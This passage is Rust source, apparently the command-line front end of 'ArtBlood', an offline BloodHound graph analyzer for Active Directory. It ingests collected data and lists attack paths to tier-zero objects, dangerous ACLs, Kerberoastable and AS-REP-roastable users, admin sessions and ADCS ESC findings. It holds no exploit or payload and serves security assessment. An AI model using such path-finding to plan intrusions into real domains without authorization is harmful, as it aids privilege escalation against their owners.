use abh_algorithms::{
    expand_group_membership, is_acl_edge, is_attack_edge, shortest_paths, EdgeProfile, PathOptions,
    PathResult,
};
use abh_cache::{
    doctor_cache, read_cache, read_manifest, write_cache, write_owned_nodes, WriteOptions,
};
use abh_graph::{merge_graphs, Graph};
use abh_ingest::{ingest_paths, ingest_source_files, IngestOptions};
use abh_output::{
    format_edges, format_nodes, format_paths, format_rows, format_stats, stats_view, OutputFormat,
};
use abh_query::{
    execute_query, insert_node_filter, search_nodes as query_search_nodes, QueryLiteral,
    QueryResult, SearchOptions,
};
use abh_schema::{is_sid, EdgeId, EdgeKind, NodeFlags, NodeId, NodeKind, PropertyValue};
use anyhow::{bail, Context, Result};
use chrono::{DateTime, Utc};
use clap::{ArgAction, Parser, Subcommand};
use roaring::RoaringBitmap;
use serde::{Deserialize, Serialize};
use serde_json::json;
use std::collections::{BTreeMap, BTreeSet};
use std::fs;
use std::io::{self, BufRead, IsTerminal, Read, Write};
use std::path::{Path, PathBuf};
use std::process::Command;
use std::str::FromStr;
use tracing_subscriber::EnvFilter;

mod relationship_help_generated;

use relationship_help_generated::{
    GeneratedHelpLineKind, GENERATED_HELP_RELATIONSHIPS, GENERATED_HELP_VARIANTS,
};

const DEFAULT_CACHE_DIRECTORY: &str = ".abh";
const DEFAULT_CACHE_NAME: &str = "cache";
const CUSTOM_QUERIES_CONFIG_NAME: &str = "custom_queries.json";
const RELATIONSHIP_COMPRESSION_TRIGGER: usize = 6;
const RELATIONSHIP_COMPRESSION_VISIBLE_LIMIT: usize = 3;
const VERSION_DISPLAY: &str = "ArtBlood v1.0.2";

#[derive(Debug, Parser)]
#[command(
    name = "abh",
    about = "High-speed offline BloodHound graph analyzer",
    after_help = "Examples:\n  abh\n      Open the interactive terminal UI using ~/.abh/cache\n  abh ingest bloodhound.zip\n      Import BloodHound data into ~/.abh/cache\n  abh query --format table 'MATCH p=shortestPath((n)-[*1..8]->(c:Computer)) WHERE c.unconstraineddelegation = true RETURN p LIMIT 25'\n      Show shortest paths to unconstrained delegation computers\n  abh blood\n      Generate the Blood report from ~/.abh/cache",
    disable_version_flag = true
)]
struct Cli {
    #[arg(short = 'q', long, global = true)]
    quiet: bool,
    #[arg(short = 'v', long, action = ArgAction::Count, global = true)]
    verbose: u8,
    #[arg(short = 'V', long = "version", global = true, action = ArgAction::SetTrue, help = "Print version")]
    version: bool,
    #[command(subcommand)]
    command: Option<Commands>,
}

#[derive(Debug, Subcommand)]
enum Commands {
    #[command(
        about = "Build a cache from BloodHound JSON files, directories, or ZIP archives",
        after_help = "Examples:\n  abh ingest bloodhound.zip\n      Import a BloodHound ZIP into the default ~/.abh/cache\n  abh ingest first.zip second.zip -o combined.bhx --progress\n      Import multiple archives into one new cache\n  abh ingest first.zip,second.zip --append\n      Merge additional archives into the default cache\n  abh ingest ./bloodhound-json --source-name CORP --force\n      Import JSON files from a directory and overwrite the default cache"
    )]
    Ingest {
        #[arg(required = true, value_delimiter = ',')]
        inputs: Vec<PathBuf>,
        #[arg(
            short = 'o',
            long = "output",
            help = "Cache output path (default: ~/.abh/cache)"
        )]
        output: Option<PathBuf>,
        #[arg(long)]
        force: bool,
        #[arg(long, help = "Merge inputs into an existing output cache")]
        append: bool,
        #[arg(long)]
        threads: Option<usize>,
        #[arg(long)]
        no_index: bool,
        #[arg(long)]
        strict: bool,
        #[arg(long)]
        allow_unknown: bool,
        #[arg(long)]
        source_name: Option<String>,
        #[arg(long)]
        progress: bool,
    },
    #[command(about = "Show graph counts and optional breakdowns")]
    Stats {
        cache: Option<PathBuf>,
        #[arg(long, default_value = "table")]
        format: String,
        #[arg(long)]
        by_kind: bool,
        #[arg(long)]
        by_edge_kind: bool,
    },
    #[command(about = "Search nodes by name, SID, DN, or object id")]
    Search {
        #[arg(long, default_value = "*")]
        kind: String,
        #[arg(long)]
        exact: bool,
        #[arg(long)]
        regex: bool,
        #[arg(long, default_value_t = 50)]
        limit: usize,
        #[arg(long, default_value = "table")]
        format: String,
        cache_or_query: String,
        query: Option<String>,
    },
    #[command(about = "Show node details, edges, and properties")]
    Node {
        #[arg(long)]
        json: bool,
        #[arg(long)]
        edges: bool,
        #[arg(long)]
        incoming: bool,
        #[arg(long)]
        outgoing: bool,
        #[arg(long)]
        properties: bool,
        cache_or_node: String,
        node: Option<String>,
    },
    #[command(about = "Show relationship details and properties")]
    Edge {
        #[arg(long)]
        json: bool,
        #[arg(long)]
        properties: bool,
        cache_or_edge: String,
        edge: Option<String>,
    },
    #[command(about = "Find shortest paths between two objects")]
    Path {
        cache: Option<PathBuf>,
        #[arg(long = "from")]
        from: String,
        #[arg(long = "to")]
        to: String,
        #[arg(long = "edges", default_value = "attack")]
        edges: String,
        #[arg(long, default_value_t = 8)]
        max_depth: usize,
        #[arg(long, default_value_t = 10)]
        limit: usize,
        #[arg(long, default_value = "table")]
        format: String,
        #[arg(long)]
        explain: bool,
    },
    #[command(about = "Find attack paths from owned nodes to tier-zero targets")]
    OwnedToTier0 {
        cache: Option<PathBuf>,
        #[arg(long, default_value_t = 8)]
        max_depth: usize,
        #[arg(long, default_value_t = 10)]
        limit: usize,
        #[arg(long, default_value = "table")]
        format: String,
        #[arg(short = 'o', long = "output")]
        output: Option<PathBuf>,
    },
    #[command(about = "List high-risk ACL relationships")]
    DangerousAcls {
        cache: Option<PathBuf>,
        #[arg(long, default_value = "table")]
        format: String,
        #[arg(short = 'o', long = "output")]
        output: Option<PathBuf>,
    },
    #[command(about = "List enabled Kerberoastable users")]
    Kerberoast {
        cache: Option<PathBuf>,
        #[arg(long, default_value = "table")]
        format: String,
    },
    #[command(about = "List enabled AS-REP roastable users")]
    AsrepRoast {
        cache: Option<PathBuf>,
        #[arg(long, default_value = "table")]
        format: String,
    },
    #[command(about = "List user session relationships")]
    Sessions {
        cache: Option<PathBuf>,
        #[arg(long)]
        computer: Option<String>,
        #[arg(long)]
        user: Option<String>,
        #[arg(long)]
        admin_only: bool,
        #[arg(long, default_value = "table")]
        format: String,
    },
    #[command(about = "List local admin relationships")]
    LocalAdmins {
        cache: Option<PathBuf>,
        #[arg(long)]
        computer: Option<String>,
        #[arg(long)]
        principal: Option<String>,
        #[arg(long)]
        expand_groups: bool,
        #[arg(long, default_value = "table")]
        format: String,
    },
    #[command(about = "Report ADCS ESC findings")]
    CertEsc {
        cache: Option<PathBuf>,
        #[arg(long, default_value = "table")]
        format: String,
        #[arg(short = 'o', long = "output")]
        output: Option<PathBuf>,
    },
    #[command(
        about = "Run a graph query",
        after_help = "Examples:\n  abh query 'nodes(kind=User, enabled=true)'\n      Query the default ~/.abh/cache\n  abh query 'nodes(kind=User, samaccountname~=\"pedro\")'\n      Match a scalar attribute by case-insensitive substring\n  abh query 'nodes(kind=User, logoncount>=10)'\n      Compare typed numbers and finite numeric strings\n  abh query corp.bhx 'edges(kind=GenericAll)'\n      Query a specific cache\n  abh query --format table 'edges(kind in [AdminTo, CanRDP])'\n      Show query results as a table\n  abh query --format table 'MATCH p=shortestPath((n)-[*1..8]->(c:Computer)) WHERE c.unconstraineddelegation = true RETURN p LIMIT 25'\n      Show shortest paths to unconstrained delegation computers"
    )]
    Query {
        #[arg(long, default_value = "json")]
        format: String,
        cache_or_query: String,
        query: Option<String>,
    },
    #[command(about = "Export nodes, edges, or queried paths")]
    Export {
        cache: Option<PathBuf>,
        #[arg(long, default_value = "json")]
        format: String,
        #[arg(short = 'o', long = "output")]
        output: Option<PathBuf>,
        #[arg(long)]
        nodes: bool,
        #[arg(long)]
        edges: bool,
        #[arg(long)]
        paths: Option<String>,
        #[arg(long)]
        redact: Option<String>,
    },
    #[command(about = "Compare two cache files")]
    Diff {
        old_cache: PathBuf,
        new_cache: PathBuf,
        #[arg(long, default_value = "table")]
        format: String,
        #[arg(short = 'o', long = "output")]
        output: Option<PathBuf>,
        #[arg(long)]
        redact: Option<String>,
    },
    #[command(about = "Generate a markdown assessment report")]
    Report {
        cache: Option<PathBuf>,
        #[arg(short = 'o', long = "output")]
        output: Option<PathBuf>,
        #[arg(long)]
        redact: Option<String>,
    },
    #[command(
        about = "Generate the Blood report",
        after_help = "Examples:\n  abh blood\n      Generate the Blood report from ~/.abh/cache\n  abh blood -v\n      Generate the full Blood report without compressed relationship summaries\n  abh blood -o blood-report.txt\n      Write the Blood report to a file"
    )]
    Blood {
        cache: Option<PathBuf>,
        #[arg(short = 'o', long = "output")]
        output: Option<PathBuf>,
    },
    #[command(
        about = "Serve one ArtBlood cache over local MCP stdio",
        after_help = "Examples:\n  abh mcp\n      Serve the default ~/.abh/cache\n  abh mcp --cache ./corp-cache\n      Serve one explicit cache; the server can start before it exists"
    )]
    Mcp {
        #[arg(long, help = "Fixed cache path for this MCP server instance")]
        cache: Option<PathBuf>,
    },
    #[command(about = "Open the interactive terminal UI")]
    Ui { cache: Option<PathBuf> },
    #[command(about = "Validate cache health and report issues")]
    Doctor {
        cache: Option<PathBuf>,
        #[arg(long, default_value = "table")]
        format: String,
    },
}

fn main() -> Result<()> {
    let cli = Cli::parse();
    if cli.version {
        println!("{VERSION_DISPLAY}");
        return Ok(());
    }
    let verbose = cli.verbose;
    setup_logging(cli.quiet, cli.verbose);
    let command = cli.command.unwrap_or(Commands::Ui { cache: None });
    match command {
        Commands::Ingest {
            inputs,
            output,
            force,
            append,
            threads,
            no_index: _,
            strict,
            allow_unknown,
            source_name,
            progress,
        } => {
            let output = output.map_or_else(default_cache, Ok)?;
            let cache_action = resolve_ingest_cache_action(&output, append, force)?;
            if cache_action == IngestCacheAction::Quit {
                println!(
                    "Quit without changes; {} was not modified.",
                    output.display()
                );
                return Ok(());
            }
            let options = IngestOptions {
                strict,
                allow_unknown: allow_unknown || !strict,
                threads,
                source_name: source_name.clone(),
                progress,
                ..IngestOptions::default()
            };
            let new_graph = ingest_paths(&inputs, &options)?;
            let input_sources = ingest_source_files(&inputs, source_name.as_deref());
            let (graph, source_files, force) = if cache_action == IngestCacheAction::Append {
                let existing = read_cache(&output).with_context(|| {
                    format!("reading existing cache {} for append", output.display())
                })?;
                let mut source_files = read_manifest(&output)
                    .with_context(|| {
                        format!("reading cache manifest {} for append", output.display())
                    })?
                    .source_files;
                source_files.extend(input_sources);
                source_files.sort();
                source_files.dedup();
                (merge_graphs([&existing, &new_graph])?, source_files, true)
            } else {
                (
                    new_graph,
                    input_sources,
                    cache_action == IngestCacheAction::Rewrite,
                )
            };
            write_cache(
                &output,
                &graph,
                &WriteOptions {
                    force,
                    source_files,
                },
            )?;
            println!(
                "Wrote {} with {} nodes and {} edges from {} input(s)",
                output.display(),
                graph.nodes.len(),
                graph.edges.len(),
                inputs.len(),
            );
        }
        Commands::Stats {
            cache,
            format,
            by_kind,
            by_edge_kind,
        } => {
            let graph = load(cache)?;
            let format = OutputFormat::from_str(&format)?;
            let stats = stats_view(&graph, by_kind, by_edge_kind);
            println!("{}", format_stats(&stats, format)?);
        }
        Commands::Search {
            cache_or_query,
            query,
            kind,
            exact,
            regex,
            limit,
            format,
        } => {
            let (cache, query) = split_cache_and_value(cache_or_query, query)?;
            let graph = load(Some(cache))?;
            let format = OutputFormat::from_str(&format)?;
            let ids = search_nodes(&graph, &query, &kind, exact, regex, limit)?;
            println!("{}", format_nodes(&graph, &ids, format)?);
        }
        Commands::Node {
            cache_or_node,
            node,
            json,
            edges,
            incoming,
            outgoing,
            properties,
        } => {
            let (cache, node_query) = split_cache_and_value(cache_or_node, node)?;
            let graph = load(Some(cache))?;
            let id = graph
                .resolve_node(&node_query)
                .with_context(|| format!("node not found: {node_query}"))?;
            println!(
                "{}",
                format_node_detail(&graph, id, json, edges, incoming, outgoing, properties)?
            );
        }
        Commands::Edge {
            cache_or_edge,
            edge,
            json,
            properties,
        } => {
            let (cache, edge_query) = split_cache_and_value(cache_or_edge, edge)?;
            let graph = load(Some(cache))?;
            let edge_id = edge_query
                .parse::<EdgeId>()
                .with_context(|| format!("edge id must be numeric: {edge_query}"))?;
            ensure_edge(&graph, edge_id)?;
            println!("{}", format_edge_detail(&graph, edge_id, json, properties)?);
        }
        Commands::Path {
            cache,
            from,
            to,
            edges,
            max_depth,
            limit,
            format,
            explain: _,
        } => {
            let graph = load(cache)?;
            let paths = run_path(&graph, &from, &to, &edges, max_depth, limit)?;
            println!(
                "{}",
                format_paths(&graph, &paths, OutputFormat::from_str(&format)?)?
            );
        }
        Commands::OwnedToTier0 {
            cache,
            max_depth,
            limit,
            format,
            output,
        } => {
            let graph = load(cache)?;
            let paths = run_path(&graph, "owned", "tier0", "attack", max_depth, limit)?;
            let text = format_paths(&graph, &paths, OutputFormat::from_str(&format)?)?;
            emit_output(output, &text)?;
        }
        Commands::DangerousAcls {
            cache,
            format,
            output,
        } => {
            let graph = load(cache)?;
            let edge_ids = graph
                .edges
                .iter()
                .filter(|edge| is_acl_edge(edge.kind))
                .map(|edge| edge.id)
                .collect::<Vec<_>>();
            let text = format_edges(&graph, &edge_ids, OutputFormat::from_str(&format)?)?;
            emit_output(output, &text)?;
        }
        Commands::Kerberoast { cache, format } => {
            let graph = load(cache)?;
            let ids = graph
                .nodes
                .iter()
                .filter(|node| {
                    node.kind == NodeKind::User
                        && graph.node_enabled(node.id) == Some(true)
                        && node.flags.contains(NodeFlags::KERBEROASTABLE)
                })
                .map(|node| node.id)
                .collect::<Vec<_>>();
            println!(
                "{}",
                format_nodes(&graph, &ids, OutputFormat::from_str(&format)?)?
            );
        }
        Commands::AsrepRoast { cache, format } => {
            let graph = load(cache)?;
            let ids = graph
                .nodes
                .iter()
                .filter(|node| {
                    node.kind == NodeKind::User
                        && graph.node_enabled(node.id) == Some(true)
                        && node.flags.contains(NodeFlags::ASREP_ROASTABLE)
                })
                .map(|node| node.id)
                .collect::<Vec<_>>();
            println!(
                "{}",
                format_nodes(&graph, &ids, OutputFormat::from_str(&format)?)?
            );
        }
        Commands::Sessions {
            cache,
            computer,
            user,
            admin_only,
            format,
        } => {
            let graph = load(cache)?;
            let edge_ids = session_edges(&graph, computer.as_deref(), user.as_deref(), admin_only)?;
            println!(
                "{}",
                format_edges(&graph, &edge_ids, OutputFormat::from_str(&format)?)?
            );
        }
        Commands::LocalAdmins {
            cache,
            computer,
            principal,
            expand_groups,
            format,
        } => {
            let graph = load(cache)?;
            let edge_ids = local_admin_edges(
                &graph,
                computer.as_deref(),
                principal.as_deref(),
                expand_groups,
            )?;
            println!(
                "{}",
                format_edges(&graph, &edge_ids, OutputFormat::from_str(&format)?)?
            );
        }
        Commands::CertEsc {
            cache,
            format,
            output,
        } => {
            let graph = load(cache)?;
            let findings = cert_esc_findings(&graph);
            let text = format_cert_findings(&findings, OutputFormat::from_str(&format)?)?;
            emit_output(output, &text)?;
        }
        Commands::Query {
            cache_or_query,
            query,
            format,
        } => {
            let (cache, query) = split_cache_and_value(cache_or_query, query)?;
            let graph = load(Some(cache))?;
            let format = OutputFormat::from_str(&format)?;
            match execute_query(&graph, &query)? {
                QueryResult::Nodes(ids) => println!("{}", format_nodes(&graph, &ids, format)?),
                QueryResult::Edges(ids) => println!("{}", format_edges(&graph, &ids, format)?),
                QueryResult::Paths(paths) => println!("{}", format_paths(&graph, &paths, format)?),
                QueryResult::Rows(rows) => println!("{}", format_rows(&rows, format)?),
            }
        }
        Commands::Export {
            cache,
            format,
            output,
            nodes,
            edges,
            paths,
            redact,
        } => {
            let graph = load(cache)?;
            let format = OutputFormat::from_str(&format)?;
            let redaction = Redaction::from_option(redact.as_deref())?;
            let text = if let Some(paths) = paths {
                let query = read_query_argument(&paths)?;
                let paths = match execute_query(&graph, &query)? {
                    QueryResult::Paths(paths) => paths,
                    _ => bail!("export --paths requires a path(...) DSL query"),
                };
                export_paths(&graph, &paths, format, nodes, edges, redaction)?
            } else {
                export_graph(&graph, format, nodes, edges, redaction)?
            };
            emit_output(output, &text)?;
        }
        Commands::Diff {
            old_cache,
            new_cache,
            format,
            output,
            redact,
        } => {
            let old_graph = read_cache(&old_cache)
                .with_context(|| format!("failed to read old cache {}", old_cache.display()))?;
            let new_graph = read_cache(&new_cache)
                .with_context(|| format!("failed to read new cache {}", new_cache.display()))?;
            let redaction = Redaction::from_option(redact.as_deref())?;
            let report = diff_graphs(&old_graph, &new_graph, redaction);
            let text = format_diff_report(&report, OutputFormat::from_str(&format)?)?;
            emit_output(output, &text)?;
        }
        Commands::Report {
            cache,
            output,
            redact,
        } => {
            let graph = load(cache)?;
            let redaction = Redaction::from_option(redact.as_deref())?;
            let text = markdown_report(&graph, redaction)?;
            emit_output(output, &text)?;
        }
        Commands::Blood { cache, output } => {
            let graph = load(cache)?;
            let text = if verbose > 0 {
                blood_report_uncompressed(&graph)?
            } else {
                blood_report(&graph)?
            };
            emit_output(output, &text)?;
        }
        Commands::Mcp { cache } => {
            let cache = cache.map_or_else(default_cache, Ok)?;
            abh_mcp::run_stdio(abh_mcp::McpOptions { cache })?;
        }
        Commands::Ui { cache } => {
            let cache = cache.map_or_else(default_cache, Ok)?;
            let mut graph = load(Some(cache.clone()))?;
            run_ui(&mut graph, &cache)?;
        }
        Commands::Doctor { cache, format } => {
            let path = cache.map_or_else(default_cache, Ok)?;
            let report = doctor_cache(&path);
            let format = OutputFormat::from_str(&format)?;
            if matches!(format, OutputFormat::Json | OutputFormat::Jsonl) {
                println!("{}", serde_json::to_string_pretty(&report)?);
            } else {
                for check in &report.checks {
                    println!(
                        "{:<24} {:<4} {}",
                        check.name,
                        if check.ok { "ok" } else { "fail" },
                        check.detail
                    );
                }
                println!("Overall: {}", if report.ok { "ok" } else { "fail" });
            }
        }
    }
    Ok(())
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum IngestCacheAction {
    Create,
    Append,
    Rewrite,
    Quit,
}

fn resolve_ingest_cache_action(
    output: &Path,
    append: bool,
    force: bool,
) -> Result<IngestCacheAction> {
    if append && force {
        bail!("--append cannot be combined with --force");
    }
    if append {
        if !output.exists() {
            bail!(
                "cannot append because cache {} does not exist",
                output.display()
            );
        }
        return Ok(IngestCacheAction::Append);
    }
    if force {
        return Ok(IngestCacheAction::Rewrite);
    }
    if !output.exists() {
        return Ok(IngestCacheAction::Create);
    }
    if !io::stdin().is_terminal() || !io::stdout().is_terminal() {
        bail!(
            "cache {} already exists; rerun with --append to merge data or --force to rewrite it",
            output.display()
        );
    }

    let stdin = io::stdin();
    let stdout = io::stdout();
    let mut reader = stdin.lock();
    let mut writer = stdout.lock();
    prompt_ingest_cache_action(&mut reader, &mut writer, output)
}

fn prompt_ingest_cache_action<R: BufRead, W: Write>(
    reader: &mut R,
    writer: &mut W,
    output: &Path,
) -> Result<IngestCacheAction> {
    writeln!(writer, "Cache {} already exists.", output.display())?;
    writeln!(writer, "  [a] Append new data to the existing cache")?;
    writeln!(writer, "  [r] Rewrite the existing cache")?;
    writeln!(writer, "  [q] Quit without changes")?;

    loop {
        write!(writer, "Choose append, rewrite, or quit [a/r/q]: ")?;
        writer.flush()?;
        let mut answer = String::new();
        if reader.read_line(&mut answer)? == 0 {
            writeln!(writer, "\nNo selection received; quitting without changes.")?;
            return Ok(IngestCacheAction::Quit);
        }
        match answer.trim().to_ascii_lowercase().as_str() {
            "a" | "append" => return Ok(IngestCacheAction::Append),
            "r" | "rewrite" | "overwrite" => return Ok(IngestCacheAction::Rewrite),
            "" | "q" | "quit" | "exit" => return Ok(IngestCacheAction::Quit),
            _ => writeln!(writer, "Invalid choice. Enter a, r, or q.")?,
        }
    }
}

fn setup_logging(quiet: bool, verbose: u8) {
    let level = if quiet {
        "error"
    } else {
        match verbose {
            0 => "warn",
            1 => "info",
            2 => "debug",
            _ => "trace",
        }
    };
    let filter = EnvFilter::try_from_default_env()
        .unwrap_or_else(|_| EnvFilter::new(format!("abh={level}")));
    tracing_subscriber::fmt()
        .with_env_filter(filter)
        .with_target(false)
        .without_time()
        .init();
}

fn user_home_dir() -> Option<PathBuf> {
    #[cfg(windows)]
    let variables = ["USERPROFILE", "HOME"];
    #[cfg(not(windows))]
    let variables = ["HOME", "USERPROFILE"];

    variables.iter().find_map(|name| {
        std::env::var_os(name)
            .filter(|value| !value.is_empty())
            .map(PathBuf::from)
    })
}

fn default_cache_for_home(home: &Path) -> PathBuf {
    home.join(DEFAULT_CACHE_DIRECTORY).join(DEFAULT_CACHE_NAME)
}

fn default_cache() -> Result<PathBuf> {
    let home = user_home_dir().context(
        "cannot determine the current user's home directory; pass an explicit cache path",
    )?;
    Ok(default_cache_for_home(&home))
}

fn load(cache: Option<PathBuf>) -> Result<Graph> {
    let cache = cache.map_or_else(default_cache, Ok)?;
    read_cache(&cache).with_context(|| {
        format!(
            "failed to read cache {}; run `abh ingest <input>` first or pass a cache path",
            cache.display()
        )
    })
}

fn split_cache_and_value(
    cache_or_value: String,
    value: Option<String>,
) -> Result<(PathBuf, String)> {
    Ok(match value {
        Some(value) => (PathBuf::from(cache_or_value), value),
        None => (default_cache()?, cache_or_value),
    })
}

fn read_query_argument(value: &str) -> Result<String> {
    let path = PathBuf::from(value);
    if path.is_file() {
        fs::read_to_string(&path)
            .with_context(|| format!("failed to read query file {}", path.display()))
    } else {
        Ok(value.to_owned())
    }
}

fn search_nodes(
    graph: &Graph,
    query: &str,
    kind: &str,
    exact: bool,
    regex: bool,
    limit: usize,
) -> Result<Vec<NodeId>> {
    let kind_filter = if kind == "*" {
        None
    } else {
        Some(NodeKind::from_str(kind)?)
    };
    query_search_nodes(
        graph,
        query,
        SearchOptions {
            kind: kind_filter,
            exact,
            regex,
            limit,
        },
    )
}

fn run_path(
    graph: &Graph,
    from: &str,
    to: &str,
    edges: &str,
    max_depth: usize,
    limit: usize,
) -> Result<Vec<abh_algorithms::PathResult>> {
    let starts = graph.resolve_nodes(from);
    let targets = graph.resolve_nodes(to);
    let profile = EdgeProfile::from_str(edges)?;
    Ok(shortest_paths(
        graph,
        &starts,
        &targets,
        PathOptions {
            profile,
            max_depth,
            limit,
        },
    ))
}

fn ensure_edge(graph: &Graph, edge_id: EdgeId) -> Result<()> {
    if graph.edge(edge_id).is_none() {
        bail!("edge not found: {edge_id}");
    }
    Ok(())
}

fn format_node_detail(
    graph: &Graph,
    id: NodeId,
    json_output: bool,
    edges: bool,
    incoming: bool,
    outgoing: bool,
    properties: bool,
) -> Result<String> {
    let node = graph.node(id).context("node not found")?;
    if json_output {
        let props = if properties {
            Some(node_properties_json(graph, id))
        } else {
            None
        };
        let outgoing_edges = if outgoing || edges {
            Some(
                graph
                    .outgoing_edges(id)
                    .map(|edge| edge_json(graph, edge.id))
                    .collect::<Vec<_>>(),
            )
        } else {
            None
        };
        let incoming_edges = if incoming || edges {
            Some(
                graph
                    .incoming_edges(id)
                    .map(|edge| edge_json(graph, edge.id))
                    .collect::<Vec<_>>(),
            )
        } else {
            None
        };
        return Ok(serde_json::to_string_pretty(&json!({
            "id": id,
            "kind": node.kind,
            "name": graph.str(node.primary_name),
            "object_id": node.object_id.map(|sid| graph.str(sid)),
            "sid": node.sid.map(|sid| graph.str(sid)),
            "distinguished_name": node.distinguished_name.map(|dn| graph.str(dn)),
            "flags": node.flags.0,
            "properties": props,
            "outgoing": outgoing_edges,
            "incoming": incoming_edges
        }))?);
    }

    let mut out = String::new();
    out.push_str(&format!("Id: {}\n", id));
    out.push_str(&format!("Kind: {}\n", node.kind));
    out.push_str(&format!("Name: {}\n", graph.str(node.primary_name)));
    if let Some(object_id) = node.object_id {
        out.push_str(&format!("Object ID: {}\n", graph.str(object_id)));
    }
    if let Some(sid) = node.sid {
        out.push_str(&format!("SID: {}\n", graph.str(sid)));
    }
    if let Some(dn) = node.distinguished_name {
        out.push_str(&format!("DN: {}\n", graph.str(dn)));
    }
    out.push_str(&format!("Flags: {}\n", node.flags.0));
    if properties {
        out.push_str("\nProperties:\n");
        for (key, value) in &graph.node_props[id as usize] {
            out.push_str(&format!(
                "  {}: {}\n",
                graph.str(*key),
                graph.property_as_string(value)
            ));
        }
    }
    if outgoing || edges {
        out.push_str("\nOutgoing edges:\n");
        for edge in graph.outgoing_edges(id) {
            out.push_str(&format!(
                "  {:>8} {:<24} -> {}\n",
                edge.id,
                edge.kind,
                graph.node_name(edge.dst)
            ));
        }
    }
    if incoming || edges {
        out.push_str("\nIncoming edges:\n");
        for edge in graph.incoming_edges(id) {
            out.push_str(&format!(
                "  {:>8} {:<24} <- {}\n",
                edge.id,
                edge.kind,
                graph.node_name(edge.src)
            ));
        }
    }
    Ok(out)
}

fn format_edge_detail(
    graph: &Graph,
    id: EdgeId,
    json_output: bool,
    properties: bool,
) -> Result<String> {
    let edge = graph.edge(id).context("edge not found")?;
    if json_output {
        return Ok(serde_json::to_string_pretty(&json!({
            "id": id,
            "kind": edge.kind,
            "src": edge.src,
            "src_name": graph.node_name(edge.src),
            "dst": edge.dst,
            "dst_name": graph.node_name(edge.dst),
            "flags": edge.flags.0,
            "properties": properties.then(|| edge_properties_json(graph, id))
        }))?);
    }
    let mut out = String::new();
    out.push_str(&format!("Id: {}\n", id));
    out.push_str(&format!("Kind: {}\n", edge.kind));
    out.push_str(&format!(
        "Source: {} ({})\n",
        edge.src,
        graph.node_name(edge.src)
    ));
    out.push_str(&format!(
        "Target: {} ({})\n",
        edge.dst,
        graph.node_name(edge.dst)
    ));
    out.push_str(&format!("Flags: {}\n", edge.flags.0));
    if properties {
        out.push_str("\nProperties:\n");
        for (key, value) in &graph.edge_props[id as usize] {
            out.push_str(&format!(
                "  {}: {}\n",
                graph.str(*key),
                graph.property_as_string(value)
            ));
        }
    }
    Ok(out)
}

fn node_properties_json(graph: &Graph, id: NodeId) -> serde_json::Value {
    let mut map = serde_json::Map::new();
    if let Some(props) = graph.node_props.get(id as usize) {
        for (key, value) in props {
            map.insert(graph.str(*key).to_owned(), property_json(graph, value));
        }
    }
    serde_json::Value::Object(map)
}

fn edge_properties_json(graph: &Graph, id: EdgeId) -> serde_json::Value {
    let mut map = serde_json::Map::new();
    if let Some(props) = graph.edge_props.get(id as usize) {
        for (key, value) in props {
            map.insert(graph.str(*key).to_owned(), property_json(graph, value));
        }
    }
    serde_json::Value::Object(map)
}

fn property_json(graph: &Graph, value: &PropertyValue) -> serde_json::Value {
    match value {
        PropertyValue::String(id) => json!(graph.str(*id)),
        PropertyValue::Bool(value) => json!(value),
        PropertyValue::I64(value) => json!(value),
        PropertyValue::U64(value) => json!(value),
        PropertyValue::F64(value) => json!(value),
    }
}

fn edge_json(graph: &Graph, id: EdgeId) -> serde_json::Value {
    let Some(edge) = graph.edge(id) else {
        return serde_json::Value::Null;
    };
    json!({
        "id": id,
        "kind": edge.kind,
        "src": edge.src,
        "src_name": graph.node_name(edge.src),
        "dst": edge.dst,
        "dst_name": graph.node_name(edge.dst)
    })
}

fn session_edges(
    graph: &Graph,
    computer: Option<&str>,
    user: Option<&str>,
    admin_only: bool,
) -> Result<Vec<EdgeId>> {
    let computer_id = resolve_optional_node(graph, "computer", computer)?;
    let user_id = resolve_optional_node(graph, "user", user)?;
    Ok(graph
        .edges
        .iter()
        .filter(|edge| edge.kind == EdgeKind::HasSession)
        .filter(|edge| computer_id.is_none_or(|id| edge.src == id))
        .filter(|edge| user_id.is_none_or(|id| edge.dst == id))
        .filter(|edge| {
            !admin_only
                || graph
                    .incoming_edges(edge.src)
                    .any(|incoming| incoming.kind == EdgeKind::AdminTo)
        })
        .map(|edge| edge.id)
        .collect())
}

fn local_admin_edges(
    graph: &Graph,
    computer: Option<&str>,
    principal: Option<&str>,
    expand_groups: bool,
) -> Result<Vec<EdgeId>> {
    let computer_id = resolve_optional_node(graph, "computer", computer)?;
    let principal_set = if let Some(principal) = principal {
        let id = graph
            .resolve_node(principal)
            .with_context(|| format!("principal not found: {principal}"))?;
        if expand_groups {
            Some(expand_group_membership(graph, &[id]))
        } else {
            let mut bitmap = RoaringBitmap::new();
            bitmap.insert(id);
            Some(bitmap)
        }
    } else {
        None
    };
    Ok(graph
        .edges
        .iter()
        .filter(|edge| edge.kind == EdgeKind::AdminTo)
        .filter(|edge| computer_id.is_none_or(|id| edge.dst == id))
        .filter(|edge| {
            principal_set
                .as_ref()
                .is_none_or(|set| set.contains(edge.src))
        })
        .map(|edge| edge.id)
        .collect())
}

const UI_DEFAULT_QUERY: &str = "nodes(kind=User, enabled=true, hasspn=true)";
const UI_PAGE_STEP: usize = 20;
const UI_MOUSE_Y_OFFSET: usize = 0;
const UI_ANSI_RESET: &str = "\x1b[0m";
const UI_ANSI_BG_BLACK: &str = "\x1b[48;5;0m";
const UI_COLOR_DEFAULT: u8 = 250;
const UI_COLOR_MUTED: u8 = 244;
const UI_COLOR_BORDER: u8 = 34;
const UI_COLOR_TITLE: u8 = 45;
const UI_COLOR_SECTION: u8 = 51;
const UI_COLOR_OBJECT: u8 = 46;
const UI_COLOR_RELATION: u8 = 135;
const UI_COLOR_NUMBER: u8 = 220;
const UI_COLOR_ERROR: u8 = 196;
const UI_COLOR_TRUE: u8 = 82;
const UI_COLOR_FALSE: u8 = 203;
const UI_COLOR_BUTTON_BG: u8 = 24;
const UI_COLOR_FOCUS_BG: u8 = 22;
const UI_COLOR_HELP_TEXT: u8 = 250;
const UI_COLOR_HELP_COMMAND: u8 = 46;
const UI_COLOR_HELP_RELATIONSHIP: u8 = 135;
const UI_COLOR_HELP_OBJECT: u8 = 51;
const UI_COLOR_HELP_LINK: u8 = 39;
const UI_COLOR_HELP_PROJECT_TITLE: u8 = 220;

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum UiFocus {
    Query,
    CustomQueryName,
    Search,
    PathFrom,
    PathTo,
}

impl UiFocus {
    fn label(self) -> &'static str {
        match self {
            Self::Query => "query",
            Self::CustomQueryName => "custom query name",
            Self::Search => "search",
            Self::PathFrom => "path from",
            Self::PathTo => "path to",
        }
